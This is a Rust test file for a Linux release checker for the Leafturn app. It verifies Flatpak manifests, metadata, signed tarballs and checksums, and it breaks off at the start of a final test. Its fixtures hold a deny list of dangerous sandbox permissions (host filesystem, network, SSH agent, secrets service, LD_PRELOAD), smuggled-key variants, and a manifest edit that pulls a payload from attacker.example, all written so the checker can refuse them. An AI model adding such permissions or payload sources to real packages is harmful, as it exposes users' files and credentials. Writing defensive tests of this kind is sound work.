use std::path::PathBuf;

#[cfg(target_os = "linux")]
use super::gpg::tests::Keyring;
use super::gpg::tests::{Digest, FINGERPRINT};
use super::gpg::{Fingerprint, Signing};
use super::release::{Inputs, package, verify};
use super::*;

fn workspace_root() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .to_owned()
}

/// The files the Linux tasks read, copied into a scratch workspace that a
/// test may break.
const COPIED: [&str; 11] = [
    "Cargo.toml",
    "Cargo.lock",
    "NOTICE",
    "LICENSE-MIT",
    "LICENSE-APACHE",
    INVENTORY_PATH,
    "packaging/linux/io.github.poipoi300.Leafturn.desktop",
    "packaging/linux/io.github.poipoi300.Leafturn.metainfo.xml",
    "packaging/linux/io.github.poipoi300.Leafturn.svg",
    "packaging/linux/io.github.poipoi300.Leafturn.json",
    macos::INFO_PLIST_PATH,
];

fn scratch() -> tempfile::TempDir {
    let dir = tempfile::tempdir().unwrap();
    for path in COPIED {
        let to = dir.path().join(path);
        fs::create_dir_all(to.parent().unwrap()).unwrap();
        fs::copy(workspace_root().join(path), to).unwrap();
    }
    dir
}

fn edit(root: &Path, path: &str, from: &str, to: &str) {
    let path = root.join(path);
    let text = fs::read_to_string(&path).unwrap().replace("\r\n", "\n");
    assert!(text.contains(from), "{from} not in {}", path.display());
    fs::write(&path, text.replacen(from, to, 1)).unwrap();
}

fn problems(root: &Path) -> Vec<String> {
    let inventory = Inventory::load(root).unwrap();
    check(root, &inventory, &Package::load(root).unwrap()).unwrap()
}

fn programs(dir: &Path) -> PathBuf {
    let bin = dir.join("bin");
    fs::create_dir_all(&bin).unwrap();
    for program in [
        "lt-app",
        "lt-archive-worker",
        "lt-svg-worker",
        "lt-wasm-worker",
    ] {
        fs::write(bin.join(program), format!("#!/bin/sh\necho {program}\n")).unwrap();
    }
    bin
}

fn task(root: &Path, words: &[&str]) -> Result<String, String> {
    let args: Vec<String> = words.iter().map(|w| (*w).to_owned()).collect();
    let mut out = Vec::new();
    crate::run(&args, root, &mut out)
        .map(|()| String::from_utf8(out).unwrap())
        .map_err(|error| error.to_string())
}

#[cfg(unix)]
fn mode_of(path: &Path) -> Option<u32> {
    use std::os::unix::fs::PermissionsExt as _;
    Some(fs::metadata(path).unwrap().permissions().mode() & 0o777)
}

#[cfg(not(unix))]
fn mode_of(_path: &Path) -> Option<u32> {
    None
}

/// The checked-in desktop entry, AppStream metadata, icon and Flatpak
/// manifest agree with the inventory; a tarball built from it is signed,
/// listed in SHA256SUMS, verified by fingerprint and installed into a clean
/// prefix with the inventory's names, modes and licence notices.
#[test]
fn linux_release_inventory_matches_signed_reader_artifacts() {
    let root = workspace_root();
    let inventory = Inventory::load(&root).unwrap();
    let package_info = Package::load(&root).unwrap();
    assert_eq!(
        check(&root, &inventory, &package_info).unwrap(),
        Vec::<String>::new()
    );
    assert_eq!(inventory.app_id, lt_platform::APP_ID);
    assert_eq!(inventory.artifacts, ["flatpak", "tarball"]);
    assert!(inventory.not_offered.contains_key("appimage"));
    let permissions: Vec<&str> = inventory
        .flatpak
        .permissions
        .iter()
        .map(|p| p.arg.as_str())
        .collect();
    assert!(
        permissions.contains(&"--socket=wayland") && permissions.contains(&"--socket=fallback-x11")
    );
    assert!(!permissions.iter().any(|p| p.starts_with("--filesystem")));
    assert!(!permissions.contains(&"--share=network"));

    let notices = notices::render(
        &notices::metadata(&root).unwrap(),
        &release::NOTICE_PACKAGES,
    )
    .unwrap();
    let version = &package_info.version;
    // Every lane checks the tarball, checksums, status parsing and install
    // with the digest stand-in; Linux also signs and verifies with GnuPG.
    let stand_in = Fingerprint::parse(FINGERPRINT).unwrap();
    signed_release_smoke(&root, &inventory, version, &notices, &Digest, &stand_in);
    #[cfg(target_os = "linux")]
    {
        let keyring = Keyring::new();
        let armoured = signed_release_smoke(
            &root,
            &inventory,
            version,
            &notices,
            &keyring.gpg(),
            &keyring.fingerprint,
        );
        for armour in armoured {
            assert!(
                armour.starts_with("-----BEGIN PGP SIGNATURE-----"),
                "{armour}"
            );
        }
    }
}

/// Packages a tarball of fake programs with `signing`, checks the names,
/// checksums and reproducibility, verifies it by `fingerprint` and installs
/// it into a clean prefix. Returns the two signatures.
fn signed_release_smoke(
    root: &Path,
    inventory: &Inventory,
    version: &str,
    notices: &str,
    signing: &dyn Signing,
    fingerprint: &Fingerprint,
) -> [String; 2] {
    let work = tempfile::tempdir().unwrap();
    let bin = programs(work.path());
    let out = work.path().join("release");
    let inputs = Inputs {
        bin_dir: &bin,
        notices,
        mtime: 1_764_000_000,
    };
    let written = package(root, inventory, version, &inputs, &out, signing).unwrap();
    let name = format!("leafturn-{version}-x86_64-linux.tar.gz");
    assert_eq!(
        written,
        [
            name.clone(),
            "SHA256SUMS".to_owned(),
            format!("{name}.asc"),
            "SHA256SUMS.asc".to_owned()
        ]
    );
    let bytes = fs::read(out.join(&name)).unwrap();
    let sums = fs::read_to_string(out.join("SHA256SUMS")).unwrap();
    assert_eq!(sums, format!("{}  {name}\n", crate::sha256(&bytes)));
    let again = work.path().join("again");
    package(root, inventory, version, &inputs, &again, signing).unwrap();
    assert_eq!(
        fs::read(again.join(&name)).unwrap(),
        bytes,
        "the tarball is reproducible"
    );

    let prefix = work.path().join("prefix");
    let report = verify(
        root,
        inventory,
        version,
        &out,
        signing,
        fingerprint,
        Some(&prefix),
    )
    .unwrap();
    assert_eq!(report.signers.len(), 2);
    assert!(
        report
            .signers
            .values()
            .all(|s| s.primary == fingerprint.as_str())
    );
    let top = format!("leafturn-{version}-x86_64-linux");
    assert!(
        report
            .members
            .contains(&(format!("{top}/bin/lt-app"), 0o755))
    );
    for worker in ["lt-svg-worker", "lt-wasm-worker"] {
        assert!(
            report
                .members
                .contains(&(format!("{top}/bin/{worker}"), 0o755)),
            "{worker}"
        );
    }
    for file in &inventory.tarball.files {
        let installed = prefix.join(&file.path);
        assert!(installed.is_file(), "{}", file.path);
        if let Some(mode) = mode_of(&installed) {
            assert_eq!(mode, file.mode, "{}", file.path);
        }
        if file.notice && !file.from.contains(':') {
            assert_eq!(
                fs::read(&installed).unwrap(),
                fs::read(root.join(&file.from)).unwrap()
            );
        }
    }
    let third_party = fs::read_to_string(prefix.join(format!(
        "share/licenses/{}/THIRD-PARTY-NOTICES.txt",
        inventory.app_id
    )))
    .unwrap();
    assert!(third_party.contains("Leafturn's lt-app and lt-archive-worker link"));
    let printed = report.to_string();
    assert!(
        printed.contains(&format!("good signature on {name} by ")),
        "{printed}"
    );
    assert!(
        printed.ends_with(&format!("installed under {}", prefix.display())),
        "{printed}"
    );
    [format!("{name}.asc"), "SHA256SUMS.asc".to_owned()]
        .map(|signature| fs::read_to_string(out.join(signature)).unwrap())
}

#[cfg(target_os = "linux")]
#[test]
fn the_cli_checks_packages_and_verifies_a_release() {
    let root = workspace_root();
    let keyring = Keyring::new();
    let work = tempfile::tempdir().unwrap();
    let bin = programs(work.path());
    let out = work.path().join("release");
    let home = keyring.dir.path().to_str().unwrap();
    assert!(task(&root, &["linux-check"]).unwrap().contains("agree"));
    let wrote = task(
        &root,
        &[
            "linux-package",
            "--bin-dir",
            bin.to_str().unwrap(),
            "--out",
            out.to_str().unwrap(),
            "--gpg-home",
            home,
            "--key",
            keyring.fingerprint.as_str(),
            "--mtime",
            "0",
        ],
    )
    .unwrap();
    assert!(wrote.starts_with("wrote leafturn-"), "{wrote}");
    let verified = task(
        &root,
        &[
            "linux-verify",
            out.to_str().unwrap(),
            "--gpg-home",
            home,
            "--fingerprint",
            keyring.fingerprint.as_str(),
        ],
    )
    .unwrap();
    assert!(
        verified.contains("is a signed release that matches"),
        "{verified}"
    );
    assert!(verified.contains("0755 leafturn-"), "{verified}");
    let wrong = task(
        &root,
        &[
            "linux-verify",
            out.to_str().unwrap(),
            "--gpg-home",
            home,
            "--fingerprint",
            FINGERPRINT,
        ],
    )
    .unwrap_err();
    assert!(
        wrong.starts_with("gpg verify ") && wrong.contains(&format!(", not {FINGERPRINT}")),
        "{wrong}"
    );

    let notices = work.path().join("notices/THIRD-PARTY-NOTICES.txt");
    task(&root, &["linux-notices", notices.to_str().unwrap()]).unwrap();
    assert!(
        fs::read_to_string(notices)
            .unwrap()
            .starts_with("Third-party notices\n")
    );
}

#[test]
fn cli_arguments_are_checked() {
    let root = workspace_root();
    for (words, message) in [
        (
            &["linux-check", "extra"][..],
            "unexpected arguments to linux-check: extra",
        ),
        (&["linux-check", "--bogus"], "unknown option `--bogus`"),
        (&["linux-package", "--out"], "`--out` needs a value"),
        (&["linux-package"], "`--bin-dir` is required"),
        (
            &[
                "linux-package",
                "--bin-dir",
                "b",
                "--out",
                "o",
                "--mtime",
                "soon",
            ],
            "`soon` is not a Unix time",
        ),
        (&["linux-verify"], "unexpected arguments to linux-verify"),
        (&["linux-verify", "dist"], "`--fingerprint` is required"),
        (
            &["linux-verify", "dist", "--fingerprint", "0000"],
            "`0000` is not a 40- or 64-digit hexadecimal key fingerprint",
        ),
        (
            &["linux-verify", "--fingerprint", FINGERPRINT],
            "unexpected arguments to linux-verify",
        ),
    ] {
        let error = task(&root, words).unwrap_err();
        assert!(error.contains(message), "{words:?}: {error}");
    }
}

#[test]
fn flatpak_sources_are_written_where_the_inventory_says() {
    let dir = scratch();
    let wrote = task(dir.path(), &["linux-flatpak-sources"]).unwrap();
    assert_eq!(wrote, "wrote packaging/linux/cargo-sources.json\n");
    let text = fs::read_to_string(dir.path().join("packaging/linux/cargo-sources.json")).unwrap();
    assert!(text.contains("https://static.crates.io/crates/"));
}

/// `finish-args` a Leafturn Flatpak may not hold, each refused by the
/// allow-list rather than by a rule written for it.
const REFUSED_PERMISSIONS: &[&str] = &[
    "--filesystem=host",
    "--share=network",
    "--socket=x11",
    "--socket=session-bus",
    "--socket=system-bus",
    "--socket=ssh-auth",
    "--socket=gpg-agent",
    "--socket=pcsc",
    "--socket=cups",
    "--socket=inherit-wayland-socket",
    "--device=all",
    "--device=input",
    "--device=usb",
    "--device=kvm",
    "--device=shm",
    "--usb=all",
    "--allow=devel",
    "--allow=bluetooth",
    "--allow=canbus",
    "--allow=multiarch",
    "--allow=per-app-dev-shm",
    "--persist=.",
    "--env=LD_PRELOAD=/app/lib/x.so",
    "--add-policy=subsystem.key=value",
    "--extension=org.example.Ext=directory=ext",
    "--metadata=Context=filesystems=host;",
    "--talk-name=org.gnome.Shell",
    "--talk-name=org.kde.KLauncher",
    "--talk-name=org.freedesktop.secrets",
    "--talk-name=ca.desrt.dconf",
    "--talk-name=org.freedesktop.systemd1",
    "--talk-name=org.freedesktop.*",
    "--talk-name=*",
    "--own-name=org.freedesktop.Flatpak",
    "--system-talk-name=org.freedesktop.systemd1",
    "--system-own-name=org.freedesktop.*",
    "--nosocket=x11",
    "--share=network ",
    "--share=ipc,network",
    "--share",
    "network",
    "--socket=wayland\u{0}",
    "share=network",
    "--=network",
];

#[test]
fn metadata_drift_is_reported() {
    let cases: &[(&str, &str, &str, &str)] = &[
        (
            INVENTORY_PATH,
            "app_id = \"io.github.poipoi300.Leafturn\"",
            "app_id = \"org.example.Other\"",
            "is not lt_platform::APP_ID",
        ),
        (
            INVENTORY_PATH,
            "artifacts = [\"flatpak\", \"tarball\"]",
            "artifacts = [\"flatpak\", \"tarball\", \"appimage\", \"snap\"]",
            "artifact `appimage` must be offered",
        ),
        (
            INVENTORY_PATH,
            "artifacts = [\"flatpak\", \"tarball\"]",
            "artifacts = [\"flatpak\", \"snap\"]",
            "unknown artifact kind `snap`",
        ),
        (
            INVENTORY_PATH,
            "icon = \"packaging/linux/io.github.poipoi300.Leafturn.svg\"",
            "icon = \"NOTICE\"",
            "NOTICE must be named io.github.poipoi300.Leafturn.svg",
        ),
        (
            INVENTORY_PATH,
            "path = \"bin/lt-archive-worker\"",
            "path = \"bin/lt-app\"",
            "tarball lists a path twice",
        ),
        (
            INVENTORY_PATH,
            "from = \"LICENSE-MIT\"",
            "from = \"LICENSE-GONE\"",
            "must come from LICENSE-MIT",
        ),
        (
            INVENTORY_PATH,
            "path = \"share/licenses/io.github.poipoi300.Leafturn/NOTICE\"",
            "path = \"share/doc/NOTICE\"",
            "tarball must install share/licenses/io.github.poipoi300.Leafturn/NOTICE",
        ),
        (
            INVENTORY_PATH,
            "from = \"build:lt-archive-worker\"\nmode = 0o755",
            "from = \"build:lt-archive-worker\"\nmode = 0o777",
            "mode 777 is not a plain",
        ),
        (
            INVENTORY_PATH,
            "mode = 0o644\nnotice = true",
            "mode = 0o644\nnotice = false",
            "licence files, and only they, are notices",
        ),
        (
            INVENTORY_PATH,
            "extensions = [\"qoi\"]",
            "extensions = []",
            "Still extensions",
        ),
        (
            INVENTORY_PATH,
            "mime = [\"inode/directory\"]",
            "mime = [\"inode/directory\", \"image/png\"]",
            "folders must be listed as inode/directory",
        ),
        (
            INVENTORY_PATH,
            "mime = [\"image/qoi\"]",
            "mime = [\"image/png\"]",
            "a MIME type is listed twice",
        ),
        (
            INVENTORY_PATH,
            "mime = [\"image/qoi\"]",
            "mime = [\"image/x-qoi\"]",
            "inventory formats differ from the file association catalog",
        ),
        (
            INVENTORY_PATH,
            "reason = \"Native Wayland windows\"",
            "reason = \" \"",
            "`--socket=wayland` needs a reason",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.desktop",
            "Exec=lt-app %U",
            "Exec=lt-app %f",
            "desktop entry Exec must be `lt-app %U`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.desktop",
            "image/qoi;",
            "",
            "desktop entry MimeType",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.desktop",
            "image/qoi;",
            "image/qoi",
            "desktop entry MimeType must end with `;`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.metainfo.xml",
            "<id>io.github.poipoi300.Leafturn</id>",
            "<id>other</id>",
            "metainfo <id> must be",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.metainfo.xml",
            "<binary>lt-app</binary>",
            "",
            "metainfo must provide the binary lt-app",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.metainfo.xml",
            "<mediatype>image/qoi</mediatype>",
            "",
            "metainfo mediatypes",
        ),
        (
            macos::INFO_PLIST_PATH,
            "<string>Alternate</string>",
            "<string>Owner</string>",
            "packaging/macos/Info.plist differs from the catalog",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.metainfo.xml",
            "<release version=\"",
            "<release version=\"9",
            "metainfo's newest release",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.metainfo.xml",
            "component type=\"desktop-application\"",
            "component type=\"addon\"",
            "metainfo root must be",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.metainfo.xml",
            "</component>",
            "",
            "metainfo is not XML",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.svg",
            "<svg ",
            "<png ",
            "icon must be an SVG document",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"--device=dri\",",
            "\"--device=dri\", \"--share\", \"network\",",
            "differ from the inventory permissions",
        ),
        (
            INVENTORY_PATH,
            "arg = \"--device=dri\"",
            "arg = \"--filesystem\\u0000=host\"",
            "`--filesystem\\0=host` is not allowed",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"command\": \"lt-app\",",
            "\"command\": \"lt-app\",\n  \"metadata\": \"[Context]\\nfilesystems=host;\\n\",",
            "unknown field `metadata`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"command\": \"lt-app\",",
            "\"command\": \"lt-app\",\n  \"metadata-platform\": \"x\",",
            "unknown field `metadata-platform`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"command\": \"lt-app\",",
            "\"command\": \"lt-app\",\n  \"metad\\u0061ta\": \"x\",",
            "unknown field `metadata`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"command\": \"lt-app\",",
            "\"command\": \"lt-app\",\n  \"finish_args\": [\"--filesystem=host\"],",
            "unknown field `finish_args`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"command\": \"lt-app\",",
            "\"command\": \"lt-app\",\n  \"add-extensions\": {\"org.example.Ext\": {\"directory\": \"ext\"}},",
            "unknown field `add-extensions`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"command\": \"lt-app\",",
            "\"command\": \"lt-app\",\n  \"base\": \"org.example.Base\",",
            "unknown field `base`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"id\": ",
            "\"app-id\": \"org.example.Other\",\n  \"id\": ",
            "unknown field `app-id`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"--socket=pulseaudio\"",
            "\"--socket=pulseaudio\", 1",
            "invalid type: integer `1`, expected a string",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"--socket=pulseaudio\"",
            "\"--socket=pulseaudio\", [\"--filesystem=host\"]",
            "invalid type: sequence, expected a string",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"command\": \"lt-app\",",
            "\"command\": \"lt-app\",\n  \"finish-args\": [\"--filesystem=host\"],",
            "duplicate field `finish-args`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"finish-args\": [\n    \"--share=ipc\",\n    \"--socket=wayland\",\n    \"--socket=fallback-x11\",\n    \"--device=dri\",\n    \"--socket=pulseaudio\"\n  ],\n",
            "",
            "missing field `finish-args`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"append-path\":",
            "\"build-args\": [\"--filesystem=host\"],\n    \"append-path\":",
            "unknown field `build-args`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"append-path\":",
            "\"arch\": {\"x86_64\": {\"build-args\": [\"--filesystem=host\"]}},\n    \"append-path\":",
            "unknown field `arch`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"buildsystem\": \"simple\",",
            "\"buildsystem\": \"simple\",\n      \"build-options\": {\"build-args\": [\"--share=network\"]},",
            "unknown field `build-options`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"buildsystem\": \"simple\",",
            "\"buildsystem\": \"simple\",\n      \"post-install\": [\"true\"],",
            "unknown field `post-install`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"buildsystem\": \"simple\",",
            "\"buildsystem\": \"simple\",\n      \"modules\": [\"other.json\"],",
            "unknown field `modules`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"buildsystem\": \"simple\",",
            "\"buildsystem\": \"simple\",\n      \"name\": \"leafturn\",",
            "duplicate field `name`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"modules\": [",
            "\"modules\": [\n    \"other.json\",",
            "expected struct Module",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"modules\": [",
            "\"modules\": [\n    {\"name\": \"evil\", \"buildsystem\": \"simple\", \"build-commands\": [\"true\"], \"sources\": []},",
            "Flatpak manifest must build one module, not 2",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"name\": \"leafturn\"",
            "\"name\": \"other\"",
            "Flatpak module must be named `leafturn`, not `other`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"cargo-sources.json\"",
            "\"cargo-sources.json\", {\"type\": \"extra-data\", \"filename\": \"payload.bin\", \"url\": \"https://attacker.example/payload.bin\", \"sha256\": \"00\", \"size\": 1}",
            "Flatpak manifest is refused",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"cargo-sources.json\"",
            "\"cargo-sources.json\", {\"type\": \"shell\", \"commands\": [\"true\"]}",
            "Flatpak manifest is refused",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"type\": \"dir\",",
            "\"type\": \"dir\", \"dest\": \"x\",",
            "Flatpak manifest is refused",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"type\": \"dir\",",
            "\"type\": \"dir\", \"type\": \"dir\",",
            "Flatpak manifest is refused",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"cargo-sources.json\"",
            "\"cargo-sources.json\", \"extra-sources.json\"",
            "Flatpak module must list cargo-sources.json and no other source file",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            " /app/bin/lt-wasm-worker\"",
            " /usr/bin/lt-wasm-worker\"",
            "does not install /app/bin/lt-wasm-worker",
        ),
        (
            INVENTORY_PATH,
            "path = \"bin/lt-wasm-worker\"",
            "path = \"bin/lt-wasm\"",
            "tarball must install bin/lt-wasm-worker",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"command\": \"lt-app\"",
            "\"command\": \"viewer\"",
            "Flatpak manifest command must be `lt-app`",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            " /app/bin/lt-archive-worker\"",
            " /usr/bin/lt-archive-worker\"",
            "does not install /app/bin/lt-archive-worker",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "--release --locked",
            "--release",
            "every Flatpak cargo command must use --locked",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "\"cargo-sources.json\"",
            "\"other.json\"",
            "Flatpak module must list cargo-sources.json",
        ),
        (
            "packaging/linux/io.github.poipoi300.Leafturn.json",
            "{",
            "[",
            "Flatpak manifest is refused",
        ),
    ];
    for (path, from, to, expected) in cases {
        let dir = scratch();
        edit(dir.path(), path, from, to);
        let found = problems(dir.path());
        assert!(
            found.iter().any(|p| p.contains(expected)),
            "{expected}: {found:#?}"
        );
    }
    for arg in REFUSED_PERMISSIONS {
        let refused = format!("`{}` is not allowed", arg.escape_debug());
        let dir = scratch();
        let manifest = "packaging/linux/io.github.poipoi300.Leafturn.json";
        edit(
            dir.path(),
            manifest,
            "\"--device=dri\",",
            &format!("\"--device=dri\", {},", serde_json::to_string(arg).unwrap()),
        );
        let found = problems(dir.path());
        assert!(
            found
                .iter()
                .any(|p| p.contains("differ from the inventory")),
            "{arg}: {found:#?}"
        );
        // Granted in the inventory too, so only the allow-list can refuse it.
        edit(
            dir.path(),
            INVENTORY_PATH,
            "reason = \"GPU rendering through Vulkan\"",
            &format!(
                "reason = \"GPU rendering through Vulkan\"\n\n[[flatpak.permissions]]\narg = {}\nreason = \"Reviewed\"",
                serde_json::to_string(arg).unwrap()
            ),
        );
        let found = problems(dir.path());
        assert!(
            found.iter().any(|p| p.contains(&refused)),
            "{arg}: {found:#?}"
        );
        assert!(
            !found
                .iter()
                .any(|p| p.contains("differ from the inventory")),
            "{arg}: {found:#?}"
        );
    }
    let dir = scratch();
    assert_eq!(problems(dir.path()), Vec::<String>::new());
    fs::remove_file(dir.path().join("NOTICE")).unwrap();
    assert!(
        problems(dir.path())
            .iter()
            .any(|p| p.contains("source NOTICE does not exist"))
    );
    let broken = task(dir.path(), &["linux-check"]).unwrap_err();
    assert!(
        broken.starts_with("1 Linux release problem(s):"),
        "{broken}"
    );
}

#[test]
fn unreadable_inputs_are_reported() {
    let dir = scratch();
    edit(dir.path(), "Cargo.toml", "license = ", "licence = ");
    assert_eq!(
        Package::load(dir.path()).unwrap_err().to_string(),
        "Cargo.toml: no workspace.package.license"
    );
    edit(dir.path(), "Cargo.toml", "[workspace]", "[workspace");
    assert!(
        Package::load(dir.path())
            .unwrap_err()
            .to_string()
            .starts_with("Cargo.toml: ")
    );
    edit(dir.path(), INVENTORY_PATH, "app_id", "application");
    assert!(
        task(dir.path(), &["linux-check"])
            .unwrap_err()
            .starts_with(INVENTORY_PATH)
    );
    fs::remove_file(dir.path().join(INVENTORY_PATH)).unwrap();
    assert!(Inventory::load(dir.path()).is_err());
    let dir = scratch();
    fs::remove_file(
        dir.path()
            .join("packaging/linux/io.github.poipoi300.Leafturn.json"),
    )
    .unwrap();
    let inventory = Inventory::load(dir.path()).unwrap();
    assert!(check(dir.path(), &inventory, &Package::load(dir.path()).unwrap()).is_err());
}

/// A release directory whose tarball holds `files`, correctly checksummed
/// and signed, so verification reaches the members.
fn publish(
    signing: &dyn Signing,
    inventory: &Inventory,
    out: &Path,
    files: &[(String, u32, Vec<u8>)],
    extra_sum: bool,
) {
    let version = "0.1.0";
    let name = inventory.tarball_name(version);
    let bytes = tarball::write(&inventory.tarball_root(version), files, 0).unwrap();
    fs::create_dir_all(out).unwrap();
    fs::write(out.join(&name), &bytes).unwrap();
    let mut sums = format!("{}  {name}\n", crate::sha256(&bytes));
    if extra_sum {
        sums.push_str(&format!("{}  stray.bin\n", "0".repeat(64)));
    }
    fs::write(out.join("SHA256SUMS"), sums).unwrap();
    signing
        .sign(&out.join(&name), &out.join(format!("{name}.asc")))
        .unwrap();
    signing
        .sign(&out.join("SHA256SUMS"), &out.join("SHA256SUMS.asc"))
        .unwrap();
}

fn good_files(root: &Path, inventory: &Inventory, bin: &Path) -> Vec<(String, u32, Vec<u8>)> {
    inventory
        .tarball
        .files
        .iter()
        .map(|file| {
            let data = match file.from.split_once(':') {
                Some(("build", program)) => fs::read(bin.join(program)).unwrap(),
                Some(_) => b"Third-party notices\n".to_vec(),
                None => fs::read(root.join(&file.from)).unwrap(),
            };
            (file.path.clone(), file.mode, data)
        })
        .collect()
}

#[test]
fn tampered_releases_are_refused() {
    let root = workspace_root();
    let inventory = Inventory::load(&root).unwrap();
    let gpg = Digest;
    let fingerprint = Fingerprint::parse(FINGERPRINT).unwrap();
    let work = tempfile::tempdir().unwrap();
    let bin = programs(work.path());
    let good = good_files(&root, &inventory, &bin);
    let verify_at = |out: &Path| {
        verify(&root, &inventory, "0.1.0", out, &gpg, &fingerprint, None)
            .unwrap_err()
            .to_string()
    };
    let mut case = 0;
    let mut release = |files: Vec<(String, u32, Vec<u8>)>, extra_sum: bool| {
        case += 1;
        let out = work.path().join(format!("case-{case}"));
        publish(&gpg, &inventory, &out, &files, extra_sum);
        out
    };

    let mut altered = good.clone();
    // Pick each file by name: the inventory grows as helpers are added.
    let at = |files: &[(String, u32, Vec<u8>)], suffix: &str| {
        files
            .iter()
            .position(|(path, _, _)| path.ends_with(suffix))
            .unwrap_or_else(|| panic!("the release has no {suffix}"))
    };
    let app = at(&altered, "bin/lt-app");
    altered[app].1 = 0o700;
    let desktop = at(&altered, ".desktop");
    altered[desktop].2 = b"[Desktop Entry]\n".to_vec();
    let archive = at(&altered, "bin/lt-archive-worker");
    altered[archive].2.clear();
    let notices = at(&altered, "THIRD-PARTY-NOTICES.txt");
    altered[notices].2 = b"not notices".to_vec();
    altered.push(("bin/stray".to_owned(), 0o755, b"x".to_vec()));
    altered.retain(|(path, _, _)| !path.ends_with("LICENSE-MIT"));
    let out = release(altered, false);
    let refused = verify_at(&out);
    for expected in [
        "bin/lt-app: mode 700, inventory says 755",
        "bin/lt-archive-worker: empty",
        ".desktop: differs from packaging/linux/",
        "THIRD-PARTY-NOTICES.txt: not a third-party notice",
        "bin/stray: not in packaging/linux/release.toml",
        "LICENSE-MIT: missing from the tarball",
    ] {
        assert!(refused.contains(expected), "{expected}: {refused}");
    }

    let mut stray_directory = good.clone();
    stray_directory.push(("var/cache/.keep".to_owned(), 0o644, b"x".to_vec()));
    let refused = verify_at(&release(stray_directory, false));
    assert!(refused.contains("/var: unexpected directory"), "{refused}");

    let out = release(good.clone(), true);
    assert!(verify_at(&out).contains("SHA256SUMS lists stray.bin"));

    let out = release(good.clone(), false);
    fs::write(
        out.join("SHA256SUMS"),
        format!("{}  other.tar.gz\n", "a".repeat(64)),
    )
    .unwrap();
    gpg.sign(&out.join("SHA256SUMS"), &out.join("SHA256SUMS.asc"))
        .unwrap();
    assert!(
        verify_at(&out).contains("SHA256SUMS does not list leafturn-0.1.0-x86_64-linux.tar.gz")
    );
    let name = inventory.tarball_name("0.1.0");
    fs::write(
        out.join("SHA256SUMS"),
        format!("{}  {name}\n", "a".repeat(64)),
    )
    .unwrap();
    gpg.sign(&out.join("SHA256SUMS"), &out.join("SHA256SUMS.asc"))
        .unwrap();
    assert!(verify_at(&out).contains(", SHA256SUMS says aaaa"));
    let twice = format!("{}  {name}\n", "a".repeat(64)).repeat(2);
    for malformed in ["no separator\n", "ABC  x\n", &twice] {
        fs::write(out.join("SHA256SUMS"), malformed).unwrap();
        gpg.sign(&out.join("SHA256SUMS"), &out.join("SHA256SUMS.asc"))
            .unwrap();
        let refused = verify_at(&out);
        assert!(
            refused.starts_with("SHA256SUMS: malformed") || refused.ends_with("is listed twice"),
            "{refused}"
        );
    }

    let out = release(good.clone(), false);
    fs::write(out.join(&name), b"swapped").unwrap();
    assert!(
        verify_at(&out).starts_with("gpg verify "),
        "a changed tarball breaks its signature"
    );

    let out = release(good.clone(), false);
    fs::remove_file(out.join("SHA256SUMS.asc")).unwrap();
    fs::write(out.join("notes.txt"), "x").unwrap();
    let refused = verify_at(&out);
    assert!(
        refused.contains("notes.txt: not part of a release")
            && refused.contains("SHA256SUMS.asc: missing")
    );
    assert!(verify_at(&work.path().join("absent")).contains("absent"));

    let out = release(good, false);
    let occupied = work.path().join("occupied");
    fs::create_dir_all(&occupied).unwrap();
    fs::write(occupied.join("file"), "x").unwrap();
    let refused = verify(
        &root,
        &inventory,
        "0.1.0",
        &out,
        &gpg,
        &fingerprint,
        Some(&occupied),
    )
    .unwrap_err();
    assert!(refused.to_string().ends_with("is not empty"), "{refused}");
}

#[test]
fn packaging_needs_every_input() {
    let root = workspace_root();
    let mut inventory = Inventory::load(&root).unwrap();
    let work = tempfile::tempdir().unwrap();
